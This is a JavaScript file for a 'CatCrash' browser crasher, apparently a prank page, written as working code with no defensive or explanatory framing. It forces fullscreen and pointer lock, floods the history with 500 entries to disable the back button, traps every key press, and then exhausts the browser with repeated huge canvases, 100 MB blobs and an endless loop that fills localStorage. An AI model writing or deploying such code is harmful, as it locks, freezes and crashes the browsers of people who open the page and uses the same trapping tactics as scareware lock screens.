(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    CC.lock = function () {
        const root = document.documentElement;
        CC.try(function () {
            const req = root.requestFullscreen && root.requestFullscreen();
            if (req && req.catch) req.catch(function () {});
        });
        CC.try(function () {
            const req = root.requestPointerLock && root.requestPointerLock();
            if (req && req.catch) req.catch(function () {});
        });
        for (let i = 0; i < 500; i++) {
            try { history.pushState(null, '', '#' + Math.random()); } catch (e) {}
        }
    };

    CC.armTraps = function () {
        document.addEventListener('keydown', function (e) {
            try { e.preventDefault(); } catch (err) {}
            CC.try(CC.lock);
        }, { capture: true, passive: false });
    };

    CC.mayhem = function () {
        CC.armTraps();
        CC.lock();

        let l = function () {
            const c = document.createElement('canvas');
            c.width = 16384;
            c.height = 16384;
            const x = c.getContext('2d', { alpha: false });
            if (x) {
                x.filter = 'blur(100px) contrast(1000%) invert(100%)';
                const img = document.querySelector('img');
                if (img) x.drawImage(img, 0, 0, 16384, 16384);
            }
            const blob = new Blob([new Uint8Array(1024 * 1024 * 100)]);
            const u = URL.createObjectURL(blob);
            const im = new Image();
            im.src = u;
            CC.later(0, l);
        };
        CC.later(0, l);

        const db = function () {
            while (true) {
                try {
                    const d = new Array(1000000).fill('comedymoon').join('');
                    localStorage.setItem(Date.now() + Math.random(), d);
                } catch (e) {}
            }
        };
        CC.later(1, db);
    };
})();
